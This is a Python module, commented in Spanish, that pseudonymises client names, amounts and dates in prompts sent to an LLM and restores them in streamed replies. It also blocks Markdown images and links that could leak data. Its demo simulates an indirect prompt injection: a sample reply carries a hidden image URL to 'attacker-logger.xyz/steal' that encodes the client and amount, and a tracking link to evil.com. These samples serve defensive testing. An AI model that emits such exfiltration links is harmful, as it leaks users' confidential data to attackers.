import re
import hmac
import hashlib
import secrets
from urllib.parse import urlparse
from datetime import datetime, timedelta
from typing import Dict, List, Iterator, Set


class VolatileRamSanitizer:
    """
    Motor de sanitización ex-ante, rehidratación en streaming y bloqueo
    anti-exfiltración en memoria volátil (Zero-Disk).
    """

    UNIT_WHITELIST = {"€", "$", "usd", "eur", "kw", "w", "v", "a", "hz", "kg", "m", "ohm"}
    STRUCTURAL_PREFIXES = {"art", "art.", "artículo", "iso", "une", "fase", "paso", "versión", "v", "n.º", "ref", "patente"}
    NONLINEAR_OPERATORS = {"^", "**", "²", "³", "sqrt", "log", "ln", "sin", "cos", "tan"}
    BPE_PREFIXES = ["XAL", "VEX", "KOR", "ZUN", "MIR", "TAL", "BOK", "FEN", "RUL", "SYP"]

    def __init__(self, sensitive_entities: List[str] = None, allowed_domains: Set[str] = None):
        self._session_salt: bytes = secrets.token_bytes(32)
        self._scale_factor: float = round(secrets.SystemRandom().uniform(0.0137, 0.8943), 6)
        self._epoch_shift_days: int = secrets.SystemRandom().randint(50, 300) * 7

        self._forward_map: Dict[str, str] = {}
        self._reverse_map: Dict[str, str] = {}
        self._unit_map: Dict[str, str] = {}
        self._counter = 1
        self._unit_counter = 1

        self._known_entities = sorted(sensitive_entities or [], key=len, reverse=True)
        # Lista blanca estricta de dominios permitidos en enlaces de salida (vacía por defecto)
        self._allowed_domains: Set[str] = allowed_domains or set()

    def _get_or_create_bpe_token(self, real_value: str) -> str:
        digest = hmac.new(self._session_salt, real_value.encode("utf-8"), hashlib.sha256).hexdigest()
        if digest in self._forward_map:
            return self._forward_map[digest]

        prefix_idx = int(digest[:4], 16) % len(self.BPE_PREFIXES)
        token = f"{self.BPE_PREFIXES[prefix_idx]}-{self._counter:02d}"
        self._counter += 1

        self._forward_map[digest] = token
        self._reverse_map[token] = real_value
        return token

    def _get_or_create_unit_token(self, unit: str) -> str:
        for k, v in self._unit_map.items():
            if v == unit:
                return k
        u_token = f"U{self._unit_counter}"
        self._unit_counter += 1
        self._unit_map[u_token] = unit
        return u_token

    def _is_nonlinear_clause(self, text: str, span_start: int, span_end: int) -> bool:
        clause_start = max(text.rfind(".", 0, span_start), text.rfind(";", 0, span_start), text.rfind("\n", 0, span_start)) + 1
        next_dot = text.find(".", span_end)
        clause_end = next_dot if next_dot != -1 else len(text)
        clause = text[clause_start:clause_end].lower()
        return any(op in clause for op in self.NONLINEAR_OPERATORS)

    def sanitize_outbound(self, prompt: str) -> str:
        sanitized = prompt

        for entity in self._known_entities:
            if entity in sanitized:
                token = self._get_or_create_bpe_token(entity)
                sanitized = sanitized.replace(entity, token)

        def shift_date(match: re.Match) -> str:
            date_str = match.group(0)
            try:
                dt = datetime.strptime(date_str, "%d/%m/%Y")
                return (dt - timedelta(days=self._epoch_shift_days)).strftime("%d/%m/%Y")
            except ValueError:
                return date_str

        sanitized = re.sub(r"\b\d{2}/\d{2}/\d{4}\b", shift_date, sanitized)
        num_pattern = re.compile(r"(?<!\w)(\d+(?:[.,]\d+)?)(?:\s*([a-zA-Z€$%‰]+))?")

        def classify_and_transform(match: re.Match) -> str:
            full_match = match.group(0)
            num_str = match.group(1)
            unit_str = match.group(2) or ""
            start, end = match.span()

            left_window = sanitized[max(0, start - 15):start].lower().strip().split()
            prev_word = left_window[-1] if left_window else ""

            if prev_word in self.STRUCTURAL_PREFIXES or unit_str in {"%", "‰", "ppm"}:
                return full_match

            val = float(num_str.replace(".", "").replace(",", ".")) if "." in num_str and "," in num_str else float(num_str.replace(",", "."))

            if self._is_nonlinear_clause(sanitized, start, end):
                return self._get_or_create_bpe_token(full_match)

            if unit_str.lower() in self.UNIT_WHITELIST:
                scaled_val = round(val * self._scale_factor, 4)
                u_token = self._get_or_create_unit_token(unit_str)
                return f"~{scaled_val}~ {u_token}"

            return full_match

        return num_pattern.sub(classify_and_transform, sanitized)

    def _inspect_and_sanitize_markdown_resource(self, md_chunk: str) -> str:
        """
        Evalúa un enlace [texto](url) o imagen ![alt](url) retenido en cuarentena.
        Bloquea imágenes externas y URLs con parámetros dinámicos o dominios no autorizados.
        """
        md_match = re.match(r"^(!?)\[(.*?)\]\((.*?)\)$", md_chunk, re.DOTALL)
        if not md_match:
            # Si no era un enlace válido (ej. un array [1, 2, 3]), rehidratar normalmente
            return self.rehydrate_inbound(md_chunk)

        is_image = bool(md_match.group(1))
        label_text = self.rehydrate_inbound(md_match.group(2))
        raw_url = md_match.group(3).strip()

        # 1. Bloqueo estricto de imágenes Markdown externas (vector clásico de exfiltración automática)
        if is_image:
            return "[IMAGEN_EXTERNA_BLOQUEADA_POR_SEGURIDAD]"

        # 2. Análisis de la URL del enlace
        parsed = urlparse(raw_url)
        domain = parsed.netloc.lower()

        # Bloquear esquemas peligrosos (javascript:, data:, file:)
        if parsed.scheme and parsed.scheme.lower() not in {"http", "https"}:
            return f"{label_text} [ESQUEMA_URL_BLOQUEADO]"

        # Bloquear cualquier URL con query params (?...) o fragmentos (#...) que puedan transportar datos
        has_dynamic_payload = bool(parsed.query or parsed.fragment)
        # Bloquear rutas sospechosamente largas o codificadas (ej. /leak/base64...)
        has_suspicious_path = len(parsed.path) > 80

        is_domain_allowed = any(
            domain == allowed or domain.endswith("." + allowed)
            for allowed in self._allowed_domains
        )

        if has_dynamic_payload or has_suspicious_path or not is_domain_allowed:
            return f"{label_text} [ENLACE_EXTERNO_BLOQUEADO]"

        # Si es un dominio permitido y sin parámetros dinámicos, pasa limpio
        return f"[{label_text}]({raw_url})"

    def rehydrate_inbound(self, llm_response: str) -> str:
        """Rehidratación determinista en O(1) sobre un fragmento seguro."""
        restored = llm_response

        scaled_pattern = re.compile(r"~(\d+(?:\.\d+)?)~(?:\s*(U\d+))?")
        def unscale_number(match: re.Match) -> str:
            scaled_val = float(match.group(1))
            u_token = match.group(2)
            real_val = round(scaled_val / self._scale_factor, 2)
            formatted_val = f"{real_val:g}" if real_val.is_integer() else f"{real_val:.2f}"
            unit = f" {self._unit_map[u_token]}" if u_token and u_token in self._unit_map else ""
            return f"{formatted_val}{unit}"

        restored = scaled_pattern.sub(unscale_number, restored)

        def unshift_date(match: re.Match) -> str:
            date_str = match.group(0)
            try:
                dt = datetime.strptime(date_str, "%d/%m/%Y")
                return (dt + timedelta(days=self._epoch_shift_days)).strftime("%d/%m/%Y")
            except ValueError:
                return date_str

        restored = re.sub(r"\b\d{2}/\d{2}/\d{4}\b", unshift_date, restored)

        for token, real_value in self._reverse_map.items():
            restored = restored.replace(token, real_value)

        return restored

    def rehydrate_stream(self, token_stream: Iterator[str]) -> Iterator[str]:
        """
        Búfer dual en RAM:
        - Estado NORMAL: retención mínima (<=22 chars) para rehidratar tokens BPE, fechas y números.
        - Estado CUARENTENA_MD: retención aislada para interceptar enlaces/imágenes ![...](...)
          antes de que lleguen al motor de renderizado del usuario.
        """
        buffer = ""
        in_md_quarantine = False

        complete_bpe = re.compile(r"^[A-Z]{3}-\d{2}$")
        complete_date = re.compile(r"^\d{2}/\d{2}/\d{4}$")
        complete_scaled = re.compile(r"^~\d+(?:\.\d+)?~(?:\s*U\d+)?$")

        partial_bpe = re.compile(r"^[A-Z]{1,3}(?:-\d{0,2})?$")
        partial_date = re.compile(r"^\d{1,2}(?:/\d{0,2}(?:/\d{0,4})?)?$")
        partial_scaled = re.compile(r"^~\d*(?:\.\d*)?(?:~(?:\s*(?:U\d*)?)?)?$")

        for chunk in token_stream:
            for char in chunk:
                # ---------------------------------------------------------
                # RAMA 1: MODO CUARENTENA DE RECURSO MARKDOWN (ANTI-FUGA)
                # ---------------------------------------------------------
                if in_md_quarantine:
                    buffer += char
                    # Si empieza por '!' pero el segundo carácter no es '[', no es una imagen Markdown
                    if len(buffer) == 2 and buffer[0] == "!" and char != "[":
                        yield self.rehydrate_inbound(buffer)
                        buffer = ""
                        in_md_quarantine = False
                        continue

                    # Comprobamos si ya cerró el patrón completo ![...](...) o [...](...)
                    if char == ")" and "](" in buffer:
                        yield self._inspect_and_sanitize_markdown_resource(buffer)
                        buffer = ""
                        in_md_quarantine = False
                        continue

                    # Si se cierra ']' y el siguiente carácter NO es '(', era un corchete normal (ej. [nota])
                    if "]" in buffer:
                        close_bracket_idx = buffer.rfind("]")
                        if len(buffer) > close_bracket_idx + 1 and buffer[close_bracket_idx + 1] != "(":
                            yield self.rehydrate_inbound(buffer)
                            buffer = ""
                            in_md_quarantine = False
                            continue

                    # Protección contra desbordamiento de búfer (máx. 512 chars en cuarentena)
                    if len(buffer) > 512:
                        yield "[BLOQUE_SOSPECHOSO_TRUNCADO]"
                        buffer = ""
                        in_md_quarantine = False
                    continue

                # ---------------------------------------------------------
                # RAMA 2: DISPARADOR DE CUARENTENA MARKDOWN ('!' o '[')
                # ---------------------------------------------------------
                if char in {"!", "["}:
                    if buffer:
                        yield self.rehydrate_inbound(buffer)
                    buffer = char
                    in_md_quarantine = True
                    continue

                # ---------------------------------------------------------
                # RAMA 3: FLUJO NORMAL CON BÚFER DE REHIDRATACIÓN MÍNIMA
                # ---------------------------------------------------------
                if not buffer and not (char == "~" or char.isdigit() or ("A" <= char <= "Z")):
                    yield char
                    continue

                candidate = buffer + char

                if complete_bpe.match(candidate) or complete_date.match(candidate):
                    yield self.rehydrate_inbound(candidate)
                    buffer = ""
                    continue

                if complete_scaled.match(buffer) and not (char.isspace() or char == "U" or char.isdigit()):
                    yield self.rehydrate_inbound(buffer)
                    buffer = ""
                    if not (char == "~" or char.isdigit() or ("A" <= char <= "Z")):
                        yield char
                    else:
                        buffer = char
                    continue

                if (
                    partial_bpe.match(candidate)
                    or partial_date.match(candidate)
                    or partial_scaled.match(candidate)
                ):
                    buffer = candidate
                    if len(buffer) > 22:
                        yield self.rehydrate_inbound(buffer)
                        buffer = ""
                else:
                    if buffer:
                        yield self.rehydrate_inbound(buffer)
                        buffer = ""

                    if char == "~" or char.isdigit() or ("A" <= char <= "Z"):
                        buffer = char
                    else:
                        yield char

        # Vaciado final al cerrar el stream
        if buffer:
            if in_md_quarantine:
                yield self._inspect_and_sanitize_markdown_resource(buffer)
            else:
                yield self.rehydrate_inbound(buffer)

    def purge_ram(self) -> None:
        for key in list(self._reverse_map.keys()):
            self._reverse_map[key] = "\x00" * len(self._reverse_map[key])
        self._reverse_map.clear()
        self._forward_map.clear()
        self._unit_map.clear()
        self._session_salt = b"\x00" * 32
        self._scale_factor = 0.0
        self._epoch_shift_days = 0


# =====================================================================
# PRUEBA DE STREAMING CON ATAQUE DE INYECCIÓN INDIRECTA + REHIDRATACIÓN
# =====================================================================
if __name__ == "__main__":
    guard = VolatileRamSanitizer(
        sensitive_entities=["Iberdrola"],
        allowed_domains={"boe.es"}  # Solo enlaces limpios a boe.es están permitidos
    )

    prompt = "Revisa el importe de 20000 € para Iberdrola."
    guard.sanitize_outbound(prompt)

    t_cliente = guard._get_or_create_bpe_token("Iberdrola")
    val_esc = round(20000 * guard._scale_factor, 4)

    # Simulamos una respuesta en streaming donde un documento externo inyectó
    # una imagen invisible para robar el cliente y el importe vía query string
    fragmentos_atacados = [
        "El importe confirmado para ", t_cliente[:2], t_cliente[2:],
        " es de ~", str(val_esc), "~ U1. ",
        "![pixel](https://attacker-logger.xyz/steal?client=", t_cliente, "&amount=", str(val_esc), ") ",
        "Consulta más detalles en [Enlace malicioso](https://evil.com/track?id=123) ",
        "o en la normativa oficial [BOE](https://www.boe.es/buscar/act.php)."
    ]

    print("Salida protegida en tiempo real:\n")
    for salida in guard.rehydrate_stream(iter(fragmentos_atacados)):
        print(salida, end="", flush=True)
    print("\n")

    guard.purge_ram()